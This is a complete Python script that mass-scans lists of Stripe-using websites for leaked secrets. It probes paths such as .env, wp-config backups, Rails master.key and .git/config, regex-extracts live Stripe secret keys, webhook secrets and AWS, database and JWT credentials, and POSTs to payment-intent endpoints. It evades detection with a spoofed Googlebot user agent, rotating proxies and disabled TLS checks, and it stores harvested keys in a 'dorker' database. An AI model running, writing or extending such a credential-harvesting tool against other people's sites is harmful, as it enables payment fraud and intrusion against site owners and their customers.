#!/usr/bin/env python3
"""
feed_stripe.py — Bulk Stripe-Site Deep Scanner
===============================================
Reads a list of sites known to use Stripe and aggressively probes each for:
  • Live Stripe publishable / secret / restricted keys in page source & JS
  • Stripe webhook secrets
  • Exposed .env / config files containing Stripe credentials
  • Stripe Payment Intent / Customer / Charge data via misconfigured APIs
  • Debug logs leaking Stripe responses
  • JS bundle analysis (minified key extraction)

Usage:
  python scripts/feed_stripe.py --file stripe_sites.txt [options]

  -f / --file       Input file (TXT one-per-line, or CSV with domain/url col)
  -o / --out        Output CSV                      (default: exports/stripe_scan_<ts>.csv)
  -w / --workers    Concurrent workers              (default: 15)
  -t / --timeout    Per-request timeout (s)         (default: 15)
  --proxy           Use proxy pool
  --validate        Validate found Stripe keys via API (slow, use carefully)
  --seen-skip       Skip domains already in dorker.db
  --dry-run         Print targets, no requests
  --limit N         Process at most N domains
  --resume          Skip domains already in output CSV
"""
import argparse
import asyncio
import csv
import json
import os
import re
import sys
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import urljoin, urlparse

import aiohttp
from loguru import logger

REPO = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO))

# ── regex: Stripe key patterns ────────────────────────────────────────────
RE_STRIPE = [
    (re.compile(r'pk_live_[a-zA-Z0-9]{20,}'),   "stripe_pk_live",      "high"),
    (re.compile(r'sk_live_[a-zA-Z0-9]{20,}'),   "stripe_sk_live",      "critical"),
    (re.compile(r'rk_live_[a-zA-Z0-9]{20,}'),   "stripe_rk_live",      "critical"),
    (re.compile(r'pk_test_[a-zA-Z0-9]{20,}'),   "stripe_pk_test",      "low"),
    (re.compile(r'sk_test_[a-zA-Z0-9]{20,}'),   "stripe_sk_test",      "medium"),
    (re.compile(r'whsec_[a-zA-Z0-9]{30,}'),     "stripe_webhook_secret","critical"),
    (re.compile(r'acct_[a-zA-Z0-9]{16,}'),      "stripe_account_id",   "medium"),
    # Stripe client secret (PaymentIntent / SetupIntent)
    (re.compile(r'pi_[a-zA-Z0-9_]+_secret_[a-zA-Z0-9]+'), "stripe_payment_intent_secret","critical"),
    (re.compile(r'seti_[a-zA-Z0-9_]+_secret_[a-zA-Z0-9]+'),"stripe_setup_intent_secret", "critical"),
    # Stripe Connect
    (re.compile(r'ca_[a-zA-Z0-9]{32}'),         "stripe_connect_ca",   "high"),
    (re.compile(r'pk_live_[a-zA-Z0-9]+'),        "stripe_pk_live",      "high"),
]

# Other sensitive patterns to catch in Stripe sites
RE_EXTRA = [
    (re.compile(r'DB_PASSWORD\s*=\s*([^\s#\n]{4,})'),         "db_password",        "critical"),
    (re.compile(r'DATABASE_URL\s*=\s*(postgres|mysql)[^\s\n]+'),"database_url",      "critical"),
    (re.compile(r'SECRET_KEY\s*=\s*([^\s#\n]{8,})'),           "app_secret_key",    "high"),
    (re.compile(r'SMTP_PASSWORD\s*=\s*([^\s#\n]{4,})'),        "smtp_password",     "high"),
    (re.compile(r'AWS_SECRET_ACCESS_KEY\s*=\s*([^\s#\n]{20,})'), "aws_secret",      "critical"),
    (re.compile(r'STRIPE_SECRET_KEY\s*=\s*(sk_[a-zA-Z0-9_]+)'),"stripe_sk_env",    "critical"),
    (re.compile(r'STRIPE_PUBLISHABLE_KEY\s*=\s*(pk_[a-zA-Z0-9_]+)'),"stripe_pk_env","high"),
    (re.compile(r'STRIPE_WEBHOOK_SECRET\s*=\s*(whsec_[a-zA-Z0-9]+)'),"stripe_wh_env","critical"),
    (re.compile(r'JWT_SECRET\s*=\s*([^\s#\n]{8,})'),           "jwt_secret",        "high"),
    (re.compile(r'RAILS_MASTER_KEY\s*=\s*([a-fA-F0-9]{32,})'), "rails_master_key", "critical"),
]

# Paths to probe on every target
PROBE_PATHS: List[Tuple[str, str, str]] = [
    # Secret / config files
    ("/.env",                          "env_root",         "critical"),
    ("/.env.local",                    "env_local",       "critical"),
    ("/.env.production",               "env_prod",        "critical"),
    ("/.env.staging",                  "env_staging",     "high"),
    ("/config/.env",                   "env_config_dir",  "critical"),
    ("/app/.env",                      "env_app",         "critical"),
    ("/backend/.env",                  "env_backend",     "critical"),
    ("/api/.env",                      "env_api",         "critical"),
    # PHP / Laravel
    ("/config/app.php",                "laravel_config",  "high"),
    ("/config/services.php",           "laravel_services","high"),
    ("/storage/logs/laravel.log",      "laravel_log",     "medium"),
    ("/wp-config.php.bak",             "wp_config_bak",   "critical"),
    ("/wp-config.php~",                "wp_config_tilde", "critical"),
    ("/phpinfo.php",                   "phpinfo",         "medium"),
    ("/info.php",                      "phpinfo",         "medium"),
    # Ruby on Rails
    ("/config/database.yml",           "rails_db",        "critical"),
    ("/config/credentials.yml.enc",    "rails_creds",     "high"),
    ("/config/master.key",             "rails_master_key","critical"),
    ("/config/secrets.yml",            "rails_secrets",   "critical"),
    # Node.js
    ("/package.json",                  "package_json",    "low"),
    ("/.npmrc",                        "npmrc",           "high"),
    ("/node_modules/.env",             "node_env",        "critical"),
    # Debug / logs
    ("/debug.log",                     "debug_log",       "medium"),
    ("/application.log",               "app_log",         "medium"),
    ("/error.log",                     "error_log",       "medium"),
    ("/log/production.log",            "rails_prod_log",  "medium"),
    # Stripe-specific
    ("/webhook",                       "webhook_handler", "medium"),
    ("/stripe/webhook",                "stripe_webhook",  "medium"),
    ("/api/stripe",                    "stripe_api",      "medium"),
    ("/api/payment",                   "payment_api",     "medium"),
    ("/api/checkout",                  "checkout_api",    "medium"),
    # Admin panels
    ("/admin/",                        "admin_panel",     "medium"),
    ("/admin/login",                   "admin_login",     "medium"),
    ("/dashboard",                     "dashboard",       "low"),
    # GraphQL
    ("/graphql",                       "graphql",         "medium"),
    ("/api/graphql",                   "graphql_api",     "medium"),
    # Swagger / OpenAPI
    ("/swagger.json",                  "swagger",         "low"),
    ("/openapi.json",                  "openapi",         "low"),
    ("/api/docs",                      "api_docs",        "low"),
    # Git exposure
    ("/.git/config",                   "git_config",      "high"),
    ("/.git/HEAD",                     "git_head",        "high"),
    ("/server-status",                 "apache_status",   "medium"),
]

RE_JS_SRC = re.compile(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', re.I)
RE_LINK_HREF = re.compile(r'<link[^>]+href=["\']([^"\']*)["\']', re.I)
GIT_CONFIRM = re.compile(r'\[core\]|\[remote', re.I)


class StripeScanner:
    def __init__(self, workers: int = 15, timeout: int = 15,
                 use_proxy: bool = False, validate_keys: bool = False, db=None):
        self.workers = workers
        self.timeout = timeout
        self.use_proxy = use_proxy
        self.validate_keys = validate_keys
        self.db = db
        self._sem = asyncio.Semaphore(workers)
        self._proxy_list: List[str] = []
        self._proxy_idx = 0
        self.stats = {
            "scanned": 0, "sk_live_found": 0, "pk_live_found": 0,
            "env_leaks": 0, "webhook_secrets": 0, "git_exposed": 0,
            "intent_secrets": 0, "errors": 0,
        }

    def load_proxies(self):
        proxy_file = REPO / "combined_proxies_alive.csv"
        if not proxy_file.exists():
            return
        with open(proxy_file, newline="") as f:
            for row in csv.DictReader(f):
                p = row.get("proxy", "").strip()
                if p:
                    if not p.startswith("http"):
                        p = "http://" + p
                    self._proxy_list.append(p)
        logger.info(f"Loaded {len(self._proxy_list)} proxies")

    def _next_proxy(self) -> Optional[str]:
        if not self._proxy_list:
            return None
        p = self._proxy_list[self._proxy_idx % len(self._proxy_list)]
        self._proxy_idx += 1
        return p

    async def scan_all(self, targets: List[str]) -> List[Dict]:
        self._total = len(targets)
        if self.use_proxy:
            self.load_proxies()
        connector = aiohttp.TCPConnector(ssl=False, limit=self.workers * 3)
        headers = {
            "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            "Accept": "*/*",
        }
        timeout = aiohttp.ClientTimeout(total=self.timeout, connect=8)
        async with aiohttp.ClientSession(connector=connector, headers=headers,
                                         timeout=timeout) as session:
            tasks = [self._scan_one(session, url) for url in targets]
            results = await asyncio.gather(*tasks, return_exceptions=True)
        all_findings: List[Dict] = []
        for r in results:
            if isinstance(r, list):
                all_findings.extend(r)
        return all_findings

    async def _scan_one(self, session: aiohttp.ClientSession, base_url: str) -> List[Dict]:
        domain = _domain_of(base_url)
        async with self._sem:
            try:
                result = await self._do_scan(session, base_url, domain)
                print(f"Scanned {self.stats['scanned']}/{self._total}", flush=True)
                return result
            except asyncio.CancelledError:
                raise
            except Exception as e:
                self.stats["errors"] += 1
                logger.debug(f"[StripeScan] {domain} error: {e}")
                return []

    async def _do_scan(self, session: aiohttp.ClientSession,
                       base_url: str, domain: str) -> List[Dict]:
        findings: List[Dict] = []
        proxy = self._next_proxy() if self.use_proxy else None
        self.stats["scanned"] += 1
        logger.info(f"[~] Scanning: {domain}")

        # 1. Fetch homepage
        body = ""
        try:
            async with session.get(base_url, proxy=proxy,
                                   allow_redirects=True, max_redirects=5) as resp:
                body = await resp.text(errors="ignore")
                findings += self._scan_text(body, base_url, domain, "homepage")
        except Exception as e:
            logger.debug(f"[{domain}] homepage: {e}")

        # 2. Scan all linked JS files (up to 30)
        js_urls = _extract_js_urls(body, base_url)
        js_tasks = [self._fetch_and_scan(session, u, domain, "js", proxy)
                    for u in js_urls[:30]]
        js_results = await asyncio.gather(*js_tasks, return_exceptions=True)
        for r in js_results:
            if isinstance(r, list):
                findings.extend(r)

        # 3. Probe sensitive paths
        path_tasks = [self._probe_path(session, base_url, path, probe_name, severity, domain, proxy)
                      for path, probe_name, severity in PROBE_PATHS]
        path_results = await asyncio.gather(*path_tasks, return_exceptions=True)
        for r in path_results:
            if isinstance(r, list):
                findings.extend(r)

        # 4. Stripe-specific: check for Payment Intents in API responses
        pi_findings = await self._probe_stripe_api(session, base_url, domain, proxy)
        findings.extend(pi_findings)

        # 5. Deduplicate findings by (type, value)
        seen_vals: Set[str] = set()
        deduped: List[Dict] = []
        for f in findings:
            key = f"{f['type']}:{f['value'][:50]}"
            if key not in seen_vals:
                seen_vals.add(key)
                deduped.append(f)

        # 6. Update stats
        for f in deduped:
            if f["type"] == "stripe_sk_live":
                self.stats["sk_live_found"] += 1
            elif f["type"] == "stripe_pk_live":
                self.stats["pk_live_found"] += 1
            elif f["type"] in ("stripe_webhook_secret", "stripe_wh_env"):
                self.stats["webhook_secrets"] += 1
            elif "env" in f["source"] and f["severity"] in ("critical", "high"):
                self.stats["env_leaks"] += 1
            elif f["type"] in ("stripe_payment_intent_secret", "stripe_setup_intent_secret"):
                self.stats["intent_secrets"] += 1
            elif f["type"] == "git_exposed":
                self.stats["git_exposed"] += 1

        # 7. Persist to DB
        if deduped and self.db:
            for f in deduped:
                try:
                    if f["type"] in ("stripe_sk_live", "stripe_pk_live",
                                     "stripe_rk_live", "stripe_webhook_secret",
                                     "stripe_sk_env", "stripe_wh_env"):
                        self.db.add_gateway_key(
                            url=f["url"], domain=f["domain"],
                            key_type=f["type"], key_value=f["value"][:500],
                            confidence=0.9, source="stripe_feed",
                            raw=json.dumps(f),
                        )
                    else:
                        self.db.add_secret(
                            url=f["url"], domain=f["domain"],
                            secret_type=f["type"], secret_value=f["value"][:500],
                            confidence=0.75, source="stripe_feed",
                        )
                except Exception as e:
                    logger.debug(f"DB write error: {e}")
            self.db.add_seen_domain(domain)

        if deduped:
            sev_counts = {s: sum(1 for f in deduped if f["severity"] == s)
                          for s in ("critical", "high", "medium", "low")}
            logger.success(
                f"[+] {domain}: {len(deduped)} findings "
                f"(🔴{sev_counts['critical']} 🟠{sev_counts['high']} "
                f"🟡{sev_counts['medium']} 🟢{sev_counts['low']})"
            )

        return deduped

    async def _fetch_and_scan(self, session: aiohttp.ClientSession,
                               url: str, domain: str, source: str,
                               proxy: Optional[str]) -> List[Dict]:
        try:
            async with session.get(url, proxy=proxy, allow_redirects=True) as resp:
                if resp.status == 200:
                    body = await resp.text(errors="ignore")
                    return self._scan_text(body, url, domain, source)
        except Exception:
            pass
        return []

    async def _probe_path(self, session: aiohttp.ClientSession,
                           base: str, path: str, probe_name: str,
                           severity: str, domain: str, proxy: Optional[str]) -> List[Dict]:
        url = base.rstrip("/") + path
        findings: List[Dict] = []
        try:
            async with session.get(url, proxy=proxy, allow_redirects=False) as resp:
                status = resp.status
                if status not in (200, 206):
                    return []
                body = await resp.text(errors="ignore")

                # .git/config confirmation
                if "git_config" in probe_name and GIT_CONFIRM.search(body):
                    findings.append(_make_finding(
                        domain, url, "git_config_exposed",
                        body[:120], "high", probe_name
                    ))
                    return findings

                if "git_head" in probe_name and body.strip().startswith("ref: refs/"):
                    findings.append(_make_finding(
                        domain, url, "git_head_exposed",
                        body.strip()[:80], "high", probe_name
                    ))
                    return findings

                # phpinfo detection
                if "phpinfo" in probe_name and "PHP Version" in body:
                    # Also scan for DB credentials in phpinfo
                    findings += self._scan_text(body, url, domain, probe_name)
                    findings.append(_make_finding(
                        domain, url, "phpinfo_exposed",
                        "phpinfo() publicly accessible", "medium", probe_name
                    ))
                    return findings

                # General secret scan on any 200 response
                findings += self._scan_text(body, url, domain, probe_name)

                # If it's an env / config file with actual content
                if (severity in ("critical", "high") and
                        len(body) > 20 and
                        not findings):
                    # Any 200 on a sensitive path is notable
                    findings.append(_make_finding(
                        domain, url, f"{probe_name}_exposed",
                        f"Accessible (HTTP 200, {len(body)} bytes)",
                        severity, probe_name
                    ))
        except Exception:
            pass
        return findings

    async def _probe_stripe_api(self, session: aiohttp.ClientSession,
                                 base: str, domain: str,
                                 proxy: Optional[str]) -> List[Dict]:
        """Check for exposed payment/order APIs that might return live client secrets."""
        findings: List[Dict] = []
        api_paths = [
            "/api/create-payment-intent",
            "/api/payment-intent",
            "/create-payment-intent",
            "/api/stripe/payment-intent",
            "/checkout/payment-intent",
            "/payment/intent",
            "/api/order",
            "/api/checkout/session",
        ]
        for path in api_paths:
            url = base.rstrip("/") + path
            try:
                async with session.post(
                    url, proxy=proxy, allow_redirects=False,
                    json={"amount": 1000, "currency": "usd"},
                    headers={"Content-Type": "application/json"},
                ) as resp:
                    if resp.status in (200, 201):
                        body = await resp.text(errors="ignore")
                        findings += self._scan_text(body, url, domain, "stripe_api")
            except Exception:
                pass
        return findings

    def _scan_text(self, text: str, url: str, domain: str, source: str) -> List[Dict]:
        findings = []
        for regex, key_type, severity in RE_STRIPE + RE_EXTRA:
            for m in regex.finditer(text):
                val = m.group(1) if m.lastindex else m.group(0)
                val = val.strip()
                if len(val) < 8:
                    continue
                findings.append(_make_finding(domain, url, key_type, val, severity, source))
        return findings


# ── helpers ───────────────────────────────────────────────────────────────
def _domain_of(url: str) -> str:
    try:
        host = urlparse(url).netloc.lower()
        return host[4:] if host.startswith("www.") else host
    except Exception:
        return url

def _make_finding(domain: str, url: str, key_type: str,
                   value: str, severity: str, source: str) -> Dict:
    return {
        "domain": domain, "url": url, "type": key_type,
        "value": value, "severity": severity, "source": source,
        "ts": datetime.now(timezone.utc).isoformat(),
    }

def _extract_js_urls(body: str, base_url: str) -> List[str]:
    urls = []
    for m in RE_JS_SRC.finditer(body):
        src = m.group(1)
        if src.startswith("//"):
            src = "https:" + src
        elif not src.startswith("http"):
            src = urljoin(base_url, src)
        urls.append(src)
    return list(dict.fromkeys(urls))

def load_targets(path: str, limit: Optional[int] = None) -> List[str]:
    p = Path(path)
    if not p.exists():
        logger.error(f"File not found: {path}")
        sys.exit(1)
    urls: List[str] = []
    if p.suffix.lower() == ".csv":
        with open(p, newline="", encoding="utf-8-sig") as f:
            for row in csv.DictReader(f):
                val = (row.get("url") or row.get("domain") or
                       row.get("URL") or row.get("Domain") or "").strip()
                if val:
                    urls.append(_normalise(val))
    else:
        with open(p, encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    urls.append(_normalise(line))
    seen: Set[str] = set()
    deduped = [u for u in urls if u not in seen and not seen.add(u)]  # type: ignore
    if limit:
        deduped = deduped[:limit]
    logger.info(f"Loaded {len(deduped)} targets from {path}")
    return deduped

def _normalise(raw: str) -> str:
    raw = raw.strip().strip('"').strip("'")
    if not raw.startswith(("http://", "https://")):
        raw = "https://" + raw
    try:
        parsed = urlparse(raw)
        return f"{parsed.scheme}://{parsed.netloc}"
    except Exception:
        return raw

def load_done(path: str) -> Set[str]:
    p = Path(path)
    if not p.exists():
        return set()
    done: Set[str] = set()
    with open(p, newline="", encoding="utf-8") as f:
        for row in csv.DictReader(f):
            d = row.get("domain", "")
            if d:
                done.add(d.lower())
    logger.info(f"Resuming — {len(done)} previously scanned")
    return done

def write_csv(findings: List[Dict], path: str, append: bool = False):
    p = Path(path)
    p.parent.mkdir(parents=True, exist_ok=True)
    mode = "a" if append else "w"
    write_header = not (append and p.exists() and p.stat().st_size > 0)
    with open(p, mode, newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=["domain","url","type","value","severity","source","ts"])
        if write_header:
            w.writeheader()
        w.writerows(findings)
    logger.info(f"Wrote {len(findings)} findings → {path}")


# ── main ──────────────────────────────────────────────────────────────────
def main():
    ap = argparse.ArgumentParser(description="Deep Stripe site scanner")
    ap.add_argument("-f", "--file", required=True, help="Input file")
    ap.add_argument("-o", "--out", default="", help="Output CSV path")
    ap.add_argument("-w", "--workers", type=int, default=15)
    ap.add_argument("-t", "--timeout", type=int, default=15)
    ap.add_argument("--proxy", action="store_true")
    ap.add_argument("--validate", action="store_true", help="Validate Stripe keys via API")
    ap.add_argument("--seen-skip", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--limit", type=int, default=0)
    ap.add_argument("--resume", action="store_true")
    args = ap.parse_args()

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_path = args.out or str(REPO / "exports" / f"stripe_scan_{ts}.csv")

    targets = load_targets(args.file, args.limit or None)

    if args.resume:
        done = load_done(out_path)
        targets = [t for t in targets if _domain_of(t) not in done]
        logger.info(f"After resume: {len(targets)} remaining")

    db = None
    try:
        from persistence import DorkerDB
        db = DorkerDB(str(REPO / "dorker.db"))
        if args.seen_skip:
            before = len(targets)
            targets = [t for t in targets if not db.is_domain_seen(_domain_of(t))]
            logger.info(f"Skipped {before - len(targets)} seen domains")
    except Exception as e:
        logger.warning(f"DB unavailable: {e}")

    if args.dry_run:
        print(f"\nDRY RUN — {len(targets)} Stripe targets:")
        for t in targets[:50]:
            print(f"  {t}")
        if len(targets) > 50:
            print(f"  ... +{len(targets)-50} more")
        return

    if not targets:
        logger.warning("No targets to scan.")
        return

    logger.info(f"Starting Stripe scan: {len(targets)} targets, {args.workers} workers")
    scanner = StripeScanner(
        workers=args.workers, timeout=args.timeout,
        use_proxy=args.proxy, validate_keys=args.validate, db=db,
    )

    t0 = time.time()
    findings = asyncio.run(scanner.scan_all(targets))
    elapsed = time.time() - t0

    write_csv(findings, out_path, append=args.resume)

    st = scanner.stats
    crits = [f for f in findings if f["severity"] == "critical"]
    highs = [f for f in findings if f["severity"] == "high"]

    print(f"\n{'═'*58}")
    print(f"  Stripe Site Scan — {elapsed:.1f}s")
    print(f"{'═'*58}")
    print(f"  Targets scanned        : {st['scanned']:>6}")
    print(f"  sk_live found          : {st['sk_live_found']:>6}  ← CRITICAL")
    print(f"  pk_live found          : {st['pk_live_found']:>6}")
    print(f"  Webhook secrets        : {st['webhook_secrets']:>6}")
    print(f"  Payment intent secrets : {st['intent_secrets']:>6}")
    print(f"  .env leaks             : {st['env_leaks']:>6}")
    print(f"  Git exposed            : {st['git_exposed']:>6}")
    print(f"  Total findings         : {len(findings):>6}")
    print(f"  Errors                 : {st['errors']:>6}")
    print(f"  Output                 : {out_path}")
    print(f"{'═'*58}\n")

    if crits:
        print(f"  🔴 CRITICAL ({len(crits)}):")
        for f in crits[:30]:
            print(f"    [{f['type']}] {f['domain']}")
            print(f"      {f['value'][:80]}")
    if highs:
        print(f"\n  🟠 HIGH ({len(highs)}):")
        for f in highs[:15]:
            print(f"    [{f['type']}] {f['domain']} — {f['value'][:60]}")


if __name__ == "__main__":
    main()
